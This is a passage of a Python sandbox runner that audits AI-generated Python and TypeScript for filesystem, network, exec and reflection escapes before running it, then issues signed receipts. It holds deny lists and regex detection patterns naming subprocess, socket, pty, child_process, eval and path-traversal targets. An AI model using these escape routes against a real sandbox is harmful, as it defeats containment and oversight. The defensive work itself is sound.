#!/usr/bin/env python3
"""Drop-In `@[contained]` Runner for Python, TypeScript, and Axon (`axon-contained`).

Brings Axon's compile-time zero-escape capability guarantee (`E1001`) directly to
unmodified AI-generated Python and TypeScript (plus `.ax` files):
  1. Static Pre-Execution Containment Audit (`E1001` before code runs even once):
     - Python: full `ast` inspection blocking unauthorized `fs`, `net`, `exec`, `eval`,
       dynamic `__import__`/`getattr` smuggling, and `..` path traversal.
     - TypeScript/JS: static import/call/dynamic-eval/process-escape scanner.
     - Axon (`.ax`): delegates directly to `/usr/local/bin/axon check`.
  2. Native Zero-Runtime Fast Path via `axon-polyglot build --bin -O 3`:
     - Pure compute Python/TS compiles to a tiny (~16 KB) standalone ELF (`10-30x` faster,
       zero CPython/Node runtime attack surface) when available and `--native` is enabled.
     - Otherwise executes under strict fail-closed resource/env isolation (`env -i`, CPU/mem limits).
  3. Tamper-Evident SHA-256 `ExecutionReceipt` + `verify-receipt`:
     - Pins `source_sha256`, `policy_sha256`, `stdout_sha256`, `mode`, `violations`, and
       `receipt_sha256` for enterprise audit trails and CI gates.
"""
from __future__ import annotations

import argparse
import ast
import hashlib
import hmac
import json
import os
import re
import resource
import subprocess
import sys
import tempfile
import time
import unittest
from dataclasses import dataclass
from datetime import datetime
from pathlib import Path
from typing import Any
from zoneinfo import ZoneInfo

ET = ZoneInfo("America/New_York")
DEFAULT_POLYGLOT_BIN = Path("/usr/local/bin/axon-polyglot")
DEFAULT_AXON_BIN = Path("/usr/local/bin/axon")

PY_SAFE_STDLIB_ALLOWLIST = frozenset({
    "__future__", "array", "binascii", "bisect", "cmath", "datetime",
    "decimal", "fractions", "hashlib", "heapq", "hmac", "itertools",
    "json", "math", "numbers", "re", "statistics", "struct",
    "zlib",
})
PY_FORBIDDEN_ATTR_PREFIXES = ("gi_", "cr_", "ag_", "f_", "tb_", "co_", "func_")
PY_FORBIDDEN_MODULE_ATTRS = frozenset({"os", "sys", "subprocess", "builtins", "importlib", "posix", "nt", "ctypes"})
PY_FS_MODULES = frozenset({
    "pathlib", "shutil", "glob", "io", "_io", "tempfile", "fileinput", "mmap",
    "sqlite3", "codecs", "linecache", "tarfile", "zipfile", "gzip", "bz2",
    "lzma", "shelve", "dbm", "csv",
})
PY_NET_MODULES = frozenset({
    "socket", "socketserver", "ssl", "urllib", "http", "ftplib", "smtplib",
    "imaplib", "poplib", "xmlrpc", "requests", "httpx", "aiohttp",
    "websockets", "grpc", "asyncio", "webbrowser",
})
PY_EXEC_MODULES = frozenset({
    "subprocess", "_posixsubprocess", "pty", "multiprocessing", "ctypes", "cffi",
    "posix", "nt", "runpy", "code", "signal", "fcntl", "os", "resource",
    "venv", "pdb",
})
PY_REFLECT_MODULES = frozenset({
    "importlib", "builtins", "sys", "inspect", "gc", "pickle", "marshal",
    "pkgutil", "zipimport", "types", "traceback", "dis", "ast",
})
PY_BLOCKED_REEXPORT_ATTRS = (
    PY_FORBIDDEN_MODULE_ATTRS
    | PY_FS_MODULES
    | PY_NET_MODULES
    | PY_EXEC_MODULES
    | PY_REFLECT_MODULES
)
PY_SENSITIVE_OS_ATTRS = {
    "system": "exec",
    "popen": "exec",
    "execl": "exec",
    "execv": "exec",
    "execve": "exec",
    "execvp": "exec",
    "execvpe": "exec",
    "posix_spawn": "exec",
    "spawnv": "exec",
    "fork": "exec",
    "kill": "exec",
    "open": "fs",
    "fdopen": "fs",
    "remove": "fs",
    "unlink": "fs",
    "rmdir": "fs",
    "mkdir": "fs",
    "makedirs": "fs",
    "rename": "fs",
    "replace": "fs",
    "symlink": "fs",
    "stat": "fs",
    "listdir": "fs",
    "scandir": "fs",
    "walk": "fs",
    "chmod": "fs",
    "chown": "fs",
    "environ": "env",
    "environb": "env",
    "getenv": "env",
}
PY_FORBIDDEN_NAMES = frozenset({
    "eval", "exec", "compile", "__import__", "breakpoint", "help",
    "globals", "locals", "vars", "getattr", "setattr", "delattr",
    "input", "__builtins__", "__loader__", "__spec__",
})
PY_SAFE_DUNDER_ATTRS = frozenset({
    "__len__", "__iter__", "__next__", "__str__", "__repr__", "__hash__",
    "__eq__", "__ne__", "__lt__", "__le__", "__gt__", "__ge__",
    "__add__", "__sub__", "__mul__", "__truediv__", "__floordiv__", "__mod__",
})

_TS_WS = r"""(?:[\s\ufeff]|/\*[\s\S]*?\*/|(?:<!--|-->|//)[^\n\r\u2028\u2029]*[\n\r\u2028\u2029])*"""
TS_RULES: tuple[tuple[str, str, re.Pattern[str], str], ...] = (
    ("AXON-E1001-FS", "fs", re.compile(rf"""\b(?:(?:from|import){_TS_WS}['"`](?:node:)?(?:fs(?:/promises)?|sqlite)['"`]|Deno\.(?:read|write|open|remove)|Bun\.(?:file|write))"""), "filesystem/sqlite access not permitted without --fs grant"),
    ("AXON-E1001-NET", "net", re.compile(rf"""\b(?:fetch\b|WebSocket\b|XMLHttpRequest\b|(?:from|import){_TS_WS}['"`](?:node:)?(?:http|https|http2|net|dgram|tls|dns)['"`])"""), "network access not permitted without --net grant"),
    ("AXON-E1001-EXEC", "exec", re.compile(rf"""\b(?:(?:from|import){_TS_WS}['"`](?:node:)?(?:child_process|worker_threads|cluster|vm|module|inspector(?:/promises)?|os|process)['"`]|require\b|createRequire\b|getBuiltinModule\b|Bun\.spawn\b|Deno\.(?:Command|run)\b|execSync\b|spawnSync\b)"""), "process/VM/module execution not permitted without --exec grant"),
    ("AXON-E1001-EVAL", "eval", re.compile(rf"""\b(?:eval|Function|Reflect|Proxy|global|globalThis|window|self|constructor|__proto__|getPrototypeOf|setPrototypeOf)\b|\bimport{_TS_WS}\("""), "dynamic code evaluation / reflective global or prototype access is forbidden under @[contained]"),
    ("AXON-E1001-ENV", "env", re.compile(r"""\b(?:process|Deno\.env|Bun\.env)\b"""), "host process / environment access not permitted without --env grant"),
)
TS_ANY_IMPORT_RE = re.compile(rf"""\b(?:from|import){_TS_WS}['"`]([^'"`]+)['"`]""")


@dataclass(frozen=True)
class ContainmentPolicy:
    fs_allow: tuple[str, ...] = ()
    net_allow: tuple[str, ...] = ()
    exec_allow: tuple[str, ...] = ()
    allow_env: bool = False
    allow_eval: bool = False
    timeout_s: float = 15.0
    max_mem_mb: int = 512

    def to_dict(self) -> dict[str, Any]:
        return {
            "fs": list(self.fs_allow),
            "net": list(self.net_allow),
            "exec": list(self.exec_allow),
            "env": self.allow_env,
            "eval": self.allow_eval,
            "timeout_s": self.timeout_s,
            "max_mem_mb": self.max_mem_mb,
        }

    def digest_sha256(self) -> str:
        return hashlib.sha256(json.dumps(self.to_dict(), sort_keys=True).encode("utf-8")).hexdigest()


@dataclass(frozen=True)
class Violation:
    rule_id: str
    capability: str
    line: int
    col: int
    message: str
    remediation: str

    def to_dict(self) -> dict[str, Any]:
        return {
            "rule_id": self.rule_id,
            "capability": self.capability,
            "line": self.line,
            "col": self.col,
            "message": self.message,
            "remediation": self.remediation,
        }


def _now_et() -> str:
    return datetime.now(ET).strftime("%Y-%m-%d %H:%M:%S %Z")


def _sha256_str(text: str) -> str:
    return hashlib.sha256(text.encode("utf-8", errors="replace")).hexdigest()


def _path_is_allowed(raw_path: str, allowed_prefixes: tuple[str, ...]) -> tuple[bool, str]:
    """Fail-closed lexical path check: ALWAYS refuses `..` traversal; matches normalized prefix."""
    p = raw_path.strip()
    if not p:
        return False, "empty_path"
    parts = [seg for seg in p.replace("\\", "/").split("/") if seg]
    if ".." in parts:
        return False, "path_traversal_dotdot"
    if not allowed_prefixes:
        return False, "no_fs_grant"
    if "*" in allowed_prefixes:
        return True, "wildcard"
    norm = "/" + "/".join(parts) if p.startswith("/") else "/".join(parts)
    for pref in allowed_prefixes:
        pr = pref.strip().rstrip("/")
        pr_parts = [seg for seg in pr.replace("\\", "/").split("/") if seg]
        if ".." in pr_parts:
            continue
        pr_norm = "/" + "/".join(pr_parts) if pr.startswith("/") else "/".join(pr_parts)
        if norm == pr_norm or norm.startswith(pr_norm + "/"):
            return True, pr_norm
    return False, "outside_fs_allowlist"


def detect_language(path: Path) -> str:
    ext = path.suffix.lower()
    if ext == ".py":
        return "python"
    if ext in (".ts", ".mts", ".cts", ".js", ".mjs", ".cjs"):
        return "typescript"
    if ext == ".ax":
        return "axon"
    return "unknown"


def audit_python_source(source: str, policy: ContainmentPolicy) -> tuple[list[Violation], set[str]]:
    """Full Python AST containment check (`E1001` before execution). Returns `(violations, detected_caps)`."""
    violations: list[Violation] = []
    caps: set[str] = set()
    try:
        tree = ast.parse(source)
    except SyntaxError as exc:
        violations.append(
            Violation(
                rule_id="AXON-E1000-SYNTAX",
                capability="syntax",
                line=int(exc.lineno or 1),
                col=int(exc.offset or 1),
                message=f"[E1000] Python syntax error: {exc.msg}",
                remediation="Fix syntax error before contained execution.",
            )
        )
        return violations, caps

    os_aliases: set[str] = set()
    # Pass 1: collect `os` module aliases & simple variable re-bindings (`x = os`) order-independently
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                if alias.name.split(".")[0] == "os":
                    os_aliases.add(alias.asname or "os")
    changed = True
    while changed:
        changed = False
        for node in ast.walk(tree):
            if isinstance(node, ast.Assign) and isinstance(node.value, ast.Name) and node.value.id in os_aliases:
                for tgt in node.targets:
                    if isinstance(tgt, ast.Name) and tgt.id not in os_aliases:
                        os_aliases.add(tgt.id)
                        changed = True

    # Pre-pass: track direct `open(...)` call target Name nodes so aliasing `f = open` is caught
    direct_open_name_ids: set[int] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Name) and node.func.id == "open":
            direct_open_name_ids.add(id(node.func))

    def _audit_import_root(root_mod: str, full_name: str, line: int, col: int) -> None:
        # Only exact top-level allowlisted stdlib modules are permitted (blocks submodules like `json.tool`)
        if full_name in PY_SAFE_STDLIB_ALLOWLIST:
            return
        if root_mod in PY_SAFE_STDLIB_ALLOWLIST and "." in full_name:
            caps.add("eval")
            if not policy.allow_eval:
                violations.append(Violation(
                    "AXON-E1001-EVAL", "eval", line, col,
                    f"[E1001] dotted stdlib submodule `{full_name}` is forbidden under @[contained]",
                    f"Import top-level `{root_mod}` only.",
                ))
            return
        if root_mod in PY_FS_MODULES:
            caps.add("fs")
            if "*" not in policy.fs_allow:
                violations.append(Violation(
                    "AXON-E1001-FS", "fs", line, col,
                    f"[E1001] import `{full_name}` is not permitted under scoped @[contained] `fs` policy (requires wildcard or literal `open()`)",
                    "Use literal `open('<allowed_dir>/...')` or remove filesystem module import.",
                ))
        elif root_mod in PY_NET_MODULES:
            caps.add("net")
            if "*" not in policy.net_allow:
                violations.append(Violation(
                    "AXON-E1001-NET", "net", line, col,
                    f"[E1001] import `{full_name}` is not permitted: no wildcard `net` grant in @[contained]",
                    "Remove network import.",
                ))
        elif root_mod in PY_EXEC_MODULES:
            caps.add("exec")
            if "*" not in policy.exec_allow:
                violations.append(Violation(
                    "AXON-E1001-EXEC", "exec", line, col,
                    f"[E1001] import `{full_name}` is not permitted: privileged OS/exec module blocked under @[contained]",
                    "Remove `os`/subprocess/posix/ctypes import.",
                ))
        elif root_mod in PY_REFLECT_MODULES:
            caps.add("eval")
            if not policy.allow_eval:
                violations.append(Violation(
                    "AXON-E1001-EVAL", "eval", line, col,
                    f"[E1001] reflective/escape module `{full_name}` is forbidden under @[contained]",
                    "Remove reflective/system module import.",
                ))
        else:
            # Fail-closed default allowlist: unknown/unverified modules cannot silently bypass containment
            caps.add("eval")
            if not policy.allow_eval:
                violations.append(Violation(
                    "AXON-E1001-EVAL", "eval", line, col,
                    f"[E1001] unallowlisted import `{full_name}` is blocked fail-closed under @[contained]",
                    "Use pure-stdlib allowlisted modules only.",
                ))

    for node in ast.walk(tree):
        line = int(getattr(node, "lineno", 1))
        col = int(getattr(node, "col_offset", 0)) + 1

        # 1. Imports (fail-closed stdlib allowlist)
        if isinstance(node, ast.Import):
            for alias in node.names:
                _audit_import_root(alias.name.split(".")[0], alias.name, line, col)

        elif isinstance(node, ast.ImportFrom):
            if int(getattr(node, "level", 0) or 0) > 0:
                caps.add("eval")
                if not policy.allow_eval:
                    violations.append(Violation(
                        "AXON-E1001-EVAL", "eval", line, col,
                        f"[E1001] relative import (`level={node.level}`) is forbidden under @[contained]",
                        "Use absolute allowlisted stdlib imports only.",
                    ))
                continue
            root_mod = (node.module or "").split(".")[0]
            if root_mod == "os":
                for alias in node.names:
                    if alias.name == "*":
                        caps.update({"fs", "exec", "env"})
                        violations.append(Violation(
                            "AXON-E1001-EVAL", "eval", line, col,
                            "[E1001] wildcard `from os import *` is forbidden under @[contained]",
                            "Remove `os` import.",
                        ))
                        continue
                    cap = PY_SENSITIVE_OS_ATTRS.get(alias.name, "exec")
                    caps.add(cap)
                    denied = (
                        (cap == "fs" and "*" not in policy.fs_allow)
                        or (cap == "exec" and "*" not in policy.exec_allow)
                        or (cap == "env" and not policy.allow_env)
                    )
                    if denied:
                        violations.append(Violation(
                            f"AXON-E1001-{cap.upper()}", cap, line, col,
                            f"[E1001] `from os import {alias.name}` is not permitted under @[contained]",
                            f"Remove `os.{alias.name}`.",
                        ))
            else:
                _audit_import_root(root_mod, node.module or "", line, col)
                if (node.module or "") in PY_SAFE_STDLIB_ALLOWLIST:
                    for alias in node.names:
                        if alias.name == "*" or alias.name.startswith("_") or alias.name in PY_BLOCKED_REEXPORT_ATTRS:
                            caps.add("eval")
                            if not policy.allow_eval:
                                violations.append(Violation(
                                    "AXON-E1001-EVAL", "eval", line, col,
                                    f"[E1001] disallowed symbol import `from {node.module} import {alias.name}` under @[contained]",
                                    "Import only public, non-privileged symbols from allowlisted stdlib modules.",
                                ))

        # 2. Direct Name loads (blocks aliasing `e = eval`, `f = open`, `g = getattr`, `globals`, `vars`, `__builtins__`)
        elif isinstance(node, ast.Name) and isinstance(node.ctx, ast.Load):
            if node.id in PY_FORBIDDEN_NAMES:
                caps.add("eval")
                if not policy.allow_eval:
                    violations.append(Violation(
                        "AXON-E1001-EVAL", "eval", line, col,
                        f"[E1001] reference to `{node.id}` is forbidden under @[contained] (blocks aliasing/reflection escapes)",
                        f"Remove `{node.id}`.",
                    ))
            elif node.id == "open" and id(node) not in direct_open_name_ids:
                caps.add("fs")
                if "*" not in policy.fs_allow:
                    violations.append(Violation(
                        "AXON-E1001-FS", "fs", line, col,
                        "[E1001] aliasing or indirect reference to `open` is forbidden under @[contained]",
                        "Call `open('<allowed_literal_path>')` directly or remove file I/O.",
                    ))

        # 3. Attribute access: block non-allowlisted dunders, frame/code attrs (`gi_frame`, `f_builtins`), and module re-exports (`json.codecs`)
        elif isinstance(node, ast.Attribute):
            is_bad_dunder = node.attr.startswith("__") and node.attr.endswith("__") and node.attr not in PY_SAFE_DUNDER_ATTRS
            is_frame_attr = node.attr.startswith(PY_FORBIDDEN_ATTR_PREFIXES)
            is_mod_reexport = node.attr in PY_BLOCKED_REEXPORT_ATTRS or (node.attr.startswith("_") and not node.attr.startswith("__"))
            is_format_traversal = node.attr in ("format", "format_map", "vformat", "get_field", "Formatter")
            if is_bad_dunder or is_frame_attr or is_mod_reexport or is_format_traversal:
                caps.add("eval")
                if not policy.allow_eval:
                    violations.append(Violation(
                        "AXON-E1001-EVAL", "eval", line, col,
                        f"[E1001] reflective/format-traversal attribute `{node.attr}` is forbidden under @[contained]",
                        "Remove reflective, frame, private-module, or `str.format` attribute access.",
                    ))
            elif isinstance(node.value, ast.Name) and node.value.id in os_aliases:
                cap = PY_SENSITIVE_OS_ATTRS.get(node.attr, "exec")
                caps.add(cap)
                denied = (
                    (cap == "fs" and "*" not in policy.fs_allow)
                    or (cap == "exec" and "*" not in policy.exec_allow)
                    or (cap == "env" and not policy.allow_env)
                )
                if denied:
                    violations.append(Violation(
                        f"AXON-E1001-{cap.upper()}", cap, line, col,
                        f"[E1001] `{node.value.id}.{node.attr}` is not permitted under @[contained]",
                        f"Remove `{node.value.id}.{node.attr}`.",
                    ))

        # 3b. Python 3.10+ structural pattern matching (`match x: case object(__globals__=g):`)
        elif hasattr(ast, "MatchClass") and isinstance(node, ast.MatchClass):
            for kwd in getattr(node, "kwd_attrs", ()) or ():
                is_bad = (
                    (kwd.startswith("__") and kwd.endswith("__") and kwd not in PY_SAFE_DUNDER_ATTRS)
                    or kwd.startswith(PY_FORBIDDEN_ATTR_PREFIXES)
                    or kwd in PY_BLOCKED_REEXPORT_ATTRS
                    or (kwd.startswith("_") and not kwd.startswith("__"))
                    or kwd in ("format", "format_map", "vformat", "get_field", "Formatter")
                )
                if is_bad:
                    caps.add("eval")
                    if not policy.allow_eval:
                        violations.append(Violation(
                            "AXON-E1001-EVAL", "eval", line, col,
                            f"[E1001] match-class attribute `{kwd}` is forbidden under @[contained]",
                            "Remove reflective/internal pattern-match attribute.",
                        ))

        # 4. Direct and attribute calls (`open`, dynamic exec)
        elif isinstance(node, ast.Call):
            fn_name = (
                node.func.id
                if isinstance(node.func, ast.Name)
                else (node.func.attr if isinstance(node.func, ast.Attribute) else None)
            )
            if fn_name == "open":
                caps.add("fs")
                path_arg: ast.AST | None = node.args[0] if node.args else None
                if path_arg is None:
                    for kw in node.keywords:
                        if kw.arg == "file":
                            path_arg = kw.value
                            break
                if isinstance(path_arg, ast.Constant) and isinstance(path_arg.value, str):
                    p_str = path_arg.value
                    ok_p, reason = _path_is_allowed(p_str, policy.fs_allow)
                    if not ok_p:
                        rid = "AXON-E1001-TRAVERSAL" if reason == "path_traversal_dotdot" else "AXON-E1001-FS"
                        violations.append(Violation(
                            rid, "fs", line, col,
                            f"[E1001] `open({p_str!r})` refused ({reason}): not allowed by @[contained(fs: {list(policy.fs_allow)})]",
                            "Use a path inside `--fs` with no `..` traversal, or remove file I/O.",
                        ))
                elif "*" not in policy.fs_allow:
                    violations.append(Violation(
                        "AXON-E1001-FS", "fs", line, col,
                        "[E1001] dynamic non-literal `open(...)` cannot be statically verified against @[contained] `fs` allowlist",
                        "Pass a literal path inside `--fs` or remove dynamic `open(...)`.",
                    ))
            elif fn_name in PY_FORBIDDEN_NAMES:
                caps.add("eval")
                if not policy.allow_eval:
                    violations.append(Violation(
                        "AXON-E1001-EVAL", "eval", line, col,
                        f"[E1001] `{fn_name}(...)` is forbidden under @[contained]",
                        f"Remove dynamic `{fn_name}(...)` call.",
                    ))

    # Deduplicate by (rule_id, line, message)
    dedup: dict[tuple[str, int, str], Violation] = {}
    for v in violations:
        dedup[(v.rule_id, v.line, v.message)] = v
    return sorted(dedup.values(), key=lambda v: (v.line, v.col, v.rule_id)), caps


TS_BRACKET_RE = re.compile(r"""\[([^\]]*)\]""")
# Strictly ES reserved non-identifier keywords (never contextual identifiers like `of`/`await`/`yield`)
_TS_EXPR_PREFIX_KEYWORDS = frozenset({
    "return", "throw", "typeof", "void", "delete",
    "in", "instanceof", "case", "else", "do", "new", "export", "default",
})


_JS_LINE_TERMINATORS = ("\n", "\r", "\u2028", "\u2029")


def _prev_non_ws_index(text: str, end: int) -> int:
    i = end - 1
    while i >= 0 and (text[i].isspace() or text[i] == "\ufeff"):
        i -= 1
    return i


def _has_trailing_line_comment_before(text: str, end: int) -> bool:
    """True if there is an ECMAScript LineTerminator in trailing whitespace before `end` and the preceding line contains a comment (`//`, `<!--`, `-->`)."""
    i = _prev_non_ws_index(text, end)
    if i < 0 or not any(lt in text[i + 1 : end] for lt in _JS_LINE_TERMINATORS):
        return False
    line_start = max(text.rfind(lt, 0, i + 1) for lt in _JS_LINE_TERMINATORS) + 1
    line_seg = text[line_start : i + 1]
    return any(tok in line_seg for tok in ("//", "<!--", "-->"))


def _is_ts_ident_char(ch: str) -> bool:
    """True for ASCII ident chars and fail-closed on any non-ASCII char (covers ZWNJ/ZWJ/Unicode IdentifierPart)."""
    return ch.isalnum() or ch in ("_", "$") or ord(ch) > 127


def _kw_preceded_by_member_op(source: str, kw_start: int) -> bool:
    """True if reserved keyword at `kw_start` may be a property name (`.` / `#` / inline comment), allowing standalone `//` lines above `return [x]`."""
    pos = kw_start
    while True:
        j = _prev_non_ws_index(source, pos)
        if j < 0:
            return False
        if any(lt in source[j + 1 : pos] for lt in _JS_LINE_TERMINATORS):
            line_start = max(source.rfind(lt, 0, j + 1) for lt in _JS_LINE_TERMINATORS) + 1
            line_seg = source[line_start : j + 1]
            stripped = line_seg.lstrip(" \t\ufeff")
            # Standalone whole-line `//` comment (no code before `//` on that line) -> keep scanning previous line
            if stripped.startswith("//"):
                pos = line_start
                continue
            # Inline comment after code on the preceding line -> fail closed
            if any(tok in line_seg for tok in ("//", "<!--", "-->")):
                return True
        return source[j] in (".", "#") or (j >= 1 and source[j - 1 : j + 1] == "*/")


def _is_ts_bracket_receiver(source: str, pos: int) -> bool:
    """Fail-closed check: True if text before `source[pos]` (`[`) can be a member-access receiver.

    Fail-closed on comments (`*/` or trailing `//`), optional chaining (`?.`), TS non-null
    assertions (`!`), `}` / `/` / `.`, non-ASCII Unicode IdentifierPart tails, and `.keyword` / `#keyword` receivers.
    """
    i = _prev_non_ws_index(source, pos)
    if i < 0:
        return False
    if _has_trailing_line_comment_before(source, pos):
        return True
    last = source[i]
    # Fail-closed on value/comment/regex/dot/brace/non-null endings (`*/`, `?.`, `/a/[k]`, `1.[k]`, `function(){}\n[k]`, `o![k]`)
    if last in ("]", ")", "'", '"', "`", "!", "}", "/", "."):
        return True
    if _is_ts_ident_char(last):
        start = i
        while start > 0 and _is_ts_ident_char(source[start - 1]):
            start -= 1
        ident = source[start : i + 1]
        if ident in _TS_EXPR_PREFIX_KEYWORDS:
            return _kw_preceded_by_member_op(source, start)
        return True
    return False


def _offset_to_line_col(text: str, pos: int) -> tuple[int, int]:
    line = text.count("\n", 0, pos) + 1
    last_nl = text.rfind("\n", 0, pos)
    col = (pos - last_nl) if last_nl >= 0 else (pos + 1)
    return line, col


def audit_typescript_source(source: str, policy: ContainmentPolicy) -> tuple[list[Violation], set[str]]:
    """Fail-closed static containment check on raw TS/JS source (no comment-stripper desync possible)."""
    violations: list[Violation] = []
    caps: set[str] = set()
    # Scan raw source directly (eliminates regex-literal / template-literal comment-stripping desyncs permanently)
    for um in re.finditer(r"\\u(?:[0-9a-fA-F]{4}|\{[0-9a-fA-F]+\})", source):
        caps.add("eval")
        if not policy.allow_eval:
            ln, col = _offset_to_line_col(source, um.start())
            violations.append(Violation(
                "AXON-E1001-EVAL", "eval", ln, col,
                "[E1001] Unicode escape (`\\u...`) is forbidden under strict @[contained] TS/JS audit",
                "Use plain ASCII characters.",
            ))
    # Block receiver-preceded computed bracket property access unless key is a plain non-negative integer literal (or empty `T[]` type)
    for cm in TS_BRACKET_RE.finditer(source):
        inner = cm.group(1).strip()
        if not inner or inner.isdigit():
            continue
        if _is_ts_bracket_receiver(source, cm.start()):
            caps.add("eval")
            if not policy.allow_eval:
                ln, col = _offset_to_line_col(source, cm.start())
                violations.append(Violation(
                    "AXON-E1001-EVAL", "eval", ln, col,
                    "[E1001] dynamic/computed property access (`[expr]`) is forbidden under strict @[contained]",
                    "Use static dot property access or integer-literal indexing.",
                ))
    # Fail-closed module import/re-export audit (blocks any unallowlisted `node:*`, relative, URL, or bare specifier)
    for im in TS_ANY_IMPORT_RE.finditer(source):
        spec = (im.group(1) or "").strip()
        if not spec:
            continue
        ln, col = _offset_to_line_col(source, im.start())
        norm_spec = spec.removeprefix("node:")
        if norm_spec.startswith(("fs", "sqlite")):
            caps.add("fs")
            if "*" not in policy.fs_allow:
                violations.append(Violation("AXON-E1001-FS", "fs", ln, col, f"[E1001] import `{spec}` blocked: no wildcard `fs` grant", "Remove filesystem/sqlite import."))
        elif norm_spec.startswith(("http", "https", "http2", "net", "dgram", "tls", "dns")):
            caps.add("net")
            if "*" not in policy.net_allow:
                violations.append(Violation("AXON-E1001-NET", "net", ln, col, f"[E1001] import `{spec}` blocked: no wildcard `net` grant", "Remove network import."))
        elif norm_spec.startswith(("child_process", "worker_threads", "cluster", "vm", "module", "inspector", "os", "process")):
            caps.add("exec")
            if "*" not in policy.exec_allow:
                violations.append(Violation("AXON-E1001-EXEC", "exec", ln, col, f"[E1001] import `{spec}` blocked: privileged runtime module", "Remove privileged Node import."))
        else:
            caps.add("eval")
            if not policy.allow_eval:
                violations.append(Violation("AXON-E1001-EVAL", "eval", ln, col, f"[E1001] unallowlisted TS/JS module import `{spec}` blocked fail-closed under @[contained]", "Remove external/relative/URL module import."))
    for rule_id, cap, pat, msg in TS_RULES:
        for m in pat.finditer(source):
            caps.add(cap)
            denied = (
                (cap == "fs" and "*" not in policy.fs_allow)
                or (cap == "net" and "*" not in policy.net_allow)
                or (cap == "exec" and "*" not in policy.exec_allow)
                or (cap == "env" and not policy.allow_env)
                or (cap == "eval" and not policy.allow_eval)
            )
            if denied:
                ln, col = _offset_to_line_col(source, m.start())
                violations.append(Violation(
                    rule_id, cap, ln, col,
                    f"[E1001] {msg}",
                    f"Remove `{m.group(0).strip()}` or explicitly grant `--{cap}`.",
                ))

    str_lit_re = re.compile(r"""['"`]([^'"`\n]+)['"`]""")
    src_lines = source.splitlines()
    for tm in str_lit_re.finditer(source):
        lit = tm.group(1)
        segs = [seg for seg in lit.replace("\\", "/").split("/") if seg]
        if ".." not in segs:
            continue
        ln, col = _offset_to_line_col(source, tm.start())
        line_txt = src_lines[ln - 1] if ln - 1 < len(src_lines) else ""
        if "fs" in caps or any(k in line_txt.lower() for k in ("read", "open", "path", "file", "write", "etc", "secret")):
            caps.add("fs")
            violations.append(Violation(
                "AXON-E1001-TRAVERSAL", "fs", ln, col,
                f"[E1001] path traversal `..` literal ({tm.group(0)}) refused under @[contained]",
                "Normalize paths lexically without `..` segments.",
            ))
    # Deduplicate overlapping violations by (rule_id, line, message)
    dedup: dict[tuple[str, int, str], Violation] = {}
    for v in violations:
        dedup.setdefault((v.rule_id, v.line, v.message), v)
    return sorted(dedup.values(), key=lambda v: (v.line, v.col, v.rule_id)), caps


def audit_file(path: Path, policy: ContainmentPolicy) -> dict[str, Any]:
    """Run pre-execution static containment audit on `.py`, `.ts`/`.js`, or `.ax`."""
    lang = detect_language(path)
    source = path.read_text(encoding="utf-8", errors="replace")
    if lang == "python":
        violations, caps = audit_python_source(source, policy)
    elif lang == "typescript":
        violations, caps = audit_typescript_source(source, policy)
    elif lang == "axon":
        if not DEFAULT_AXON_BIN.is_file():
            violations = [Violation(
                "AXON-CHECK-FAIL", "axon", 1, 1,
                f"[E1001] Axon compiler binary not found at {DEFAULT_AXON_BIN}",
                "Install `/usr/local/bin/axon` to audit `.ax` files.",
            )]
            caps = set()
        else:
            proc = subprocess.run([str(DEFAULT_AXON_BIN), "check", str(path)], capture_output=True, text=True, timeout=30, check=False)
            violations = []
            caps = set()
            if proc.returncode != 0:
                out_txt = ((proc.stdout or "") + "\n" + (proc.stderr or "")).strip()
                violations.append(Violation(
                    "AXON-E1001-AX" if "E1001" in out_txt else "AXON-CHECK-FAIL",
                    "axon", 1, 1, out_txt[:400], "Fix reported `axon check` error.",
                ))
    else:
        violations = [Violation(
            "AXON-E1000-SYNTAX", "syntax", 1, 1,
            f"[E1000] Unsupported file extension for @[contained] audit: {path.suffix or '(none)'}",
            "Use `.py`, `.ts`/`.js`, or `.ax` source files.",
        )]
        caps = set()

    return {
        "file": str(path),
        "language": lang,
        "source_sha256": _sha256_str(source),
        "policy": policy.to_dict(),
        "policy_sha256": policy.digest_sha256(),
        "detected_capabilities": sorted(caps),
        "ok": len(violations) == 0,
        "violation_count": len(violations),
        "violations": [v.to_dict() for v in violations],
    }


def _sign_receipt(doc: dict[str, Any]) -> dict[str, Any]:
    """Compute canonical content digest (`receipt_sha256`) + optional HMAC-SHA256 (`receipt_hmac_sha256`)."""
    body = {k: v for k, v in doc.items() if k not in ("receipt_sha256", "receipt_hmac_sha256")}
    canonical = json.dumps(body, sort_keys=True, separators=(",", ":")).encode("utf-8")
    digest = hashlib.sha256(canonical).hexdigest()
    out = dict(body)
    out["receipt_sha256"] = digest
    hmac_key = os.environ.get("AXON_RECEIPT_HMAC_KEY", "").encode("utf-8")
    if hmac_key:
        out["receipt_hmac_sha256"] = hmac.new(hmac_key, canonical, hashlib.sha256).hexdigest()
    return out


def verify_receipt(receipt: dict[str, Any]) -> bool:
    """Verify content digest (and fail-closed HMAC-SHA256 whenever `receipt_hmac_sha256` or key is present)."""
    if (
        not isinstance(receipt, dict)
        or receipt.get("schema") != "axon.contained.receipt/1"
        or not isinstance(receipt.get("receipt_sha256"), str)
    ):
        return False
    expected = _sign_receipt(receipt)
    if not hmac.compare_digest(expected["receipt_sha256"], receipt["receipt_sha256"]):
        return False
    has_hmac_field = "receipt_hmac_sha256" in receipt
    has_hmac_key = "receipt_hmac_sha256" in expected
    if has_hmac_field or has_hmac_key:
        if not (has_hmac_field and has_hmac_key):
            return False
        got_hmac = receipt.get("receipt_hmac_sha256")
        if not isinstance(got_hmac, str) or not hmac.compare_digest(expected["receipt_hmac_sha256"], got_hmac):
            return False
    return True


def _limit_child_resources(max_mem_mb: int, timeout_s: float, *, apply_rlimit_as: bool = True) -> Any:
    def _preexec() -> None:
        cpu_s = max(1, int(timeout_s) + 1)
        resource.setrlimit(resource.RLIMIT_CPU, (cpu_s, cpu_s))
        if apply_rlimit_as and max_mem_mb > 0:
            mem_b = int(max_mem_mb) * 1024 * 1024
            try:
                resource.setrlimit(resource.RLIMIT_AS, (mem_b, mem_b))
            except (ValueError, OSError):
                pass
    return _preexec


def _build_python_audit_harness(target_script: Path, policy: ContainmentPolicy) -> str:
    """Defense-in-depth PEP 578 `sys.addaudithook` runtime sandbox for `isolated_python` execution."""
    fs_allow = list(policy.fs_allow)
    net_allow = list(policy.net_allow)
    exec_allow = list(policy.exec_allow)
    return (
        "import os, sys, sysconfig\n"
        f"_TARGET = {str(target_script)!r}\n"
